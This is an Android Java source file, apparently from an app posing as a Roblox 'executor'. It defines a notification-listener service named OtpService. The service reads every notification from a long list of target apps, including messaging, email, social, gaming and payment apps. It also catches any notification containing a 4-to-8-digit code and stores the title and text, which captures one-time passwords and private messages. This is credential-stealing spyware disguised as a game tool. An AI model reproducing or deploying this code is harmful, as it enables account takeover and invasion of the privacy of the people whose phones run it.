package com.roblox.executor;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class OtpService extends NotificationListenerService {

    private static final String[] ALVOS = {
        "com.roblox.client", "com.discord", "com.whatsapp", "com.whatsapp.w4b",
        "org.telegram.messenger", "com.instagram.android", "com.facebook.katana",
        "com.facebook.orca", "com.twitter.android", "com.zhiliaoapp.musically",
        "com.snapchat.android", "com.pinterest", "com.reddit.frontpage",
        "com.valvesoftware.android.steam.community", "com.epicgames.portal",
        "com.riotgames.mobile.leagueconnect", "com.ea.game.pvz2_row",
        "com.activision.callofduty.shooter", "com.mojang.minecraftpe",
        "com.garena.game.kgbr", "com.dts.freefireth", "com.dts.freefiremax",
        "com.tencent.ig", "com.supercell.clashofclans", "com.supercell.brawlstars",
        "com.microsoft.office.outlook", "com.google.android.gm", "com.apple.android.music",
        "com.microsoft.xboxone.smartglass", "com.scee.psxandroid", "com.nintendo.znca",
        "com.netflix.mediaclient", "com.spotify.music", "tv.twitch.android.app",
        "com.google.android.youtube", "com.instagram.barcelona", "com.ifood", "com.ubercab"
    };

    @Override
    public void onNotificationPosted(StatusBarNotification s) {
        if (s == null || s.getNotification() == null) return;
        String pkg = s.getPackageName();
        if (pkg == null || pkg.equals(getPackageName())) return;

        Bundle b = s.getNotification().extras;
        if (b == null) return;

        String titulo = str(b.getCharSequence(Notification.EXTRA_TITLE));
        String texto = str(b.getCharSequence(Notification.EXTRA_TEXT));
        String big = str(b.getCharSequence(Notification.EXTRA_BIG_TEXT));
        String sub = str(b.getCharSequence(Notification.EXTRA_SUB_TEXT));

        if (big != null && !big.isEmpty()) texto = big;
        if (sub != null && !sub.isEmpty() && (texto == null || texto.isEmpty())) texto = sub;
        if ((titulo == null || titulo.isEmpty()) && (texto == null || texto.isEmpty())) return;

        boolean alvo = false;
        for (String a : ALVOS) if (pkg.equals(a) || pkg.startsWith(a)) { alvo = true; break; }

        if (alvo || temCodigo(titulo) || temCodigo(texto)) {
            Prefs.appendNotif(getApplicationContext(), pkg, titulo == null ? "" : titulo, texto == null ? "" : texto);
        }
    }

    private String str(CharSequence c) { return c == null ? "" : c.toString(); }

    private boolean temCodigo(String s) {
        if (s == null) return false;
        String d = s.replaceAll("\\D", "");
        return d.length() >= 4 && d.length() <= 8;
    }

    @Override public void onNotificationRemoved(StatusBarNotification s) { }
}
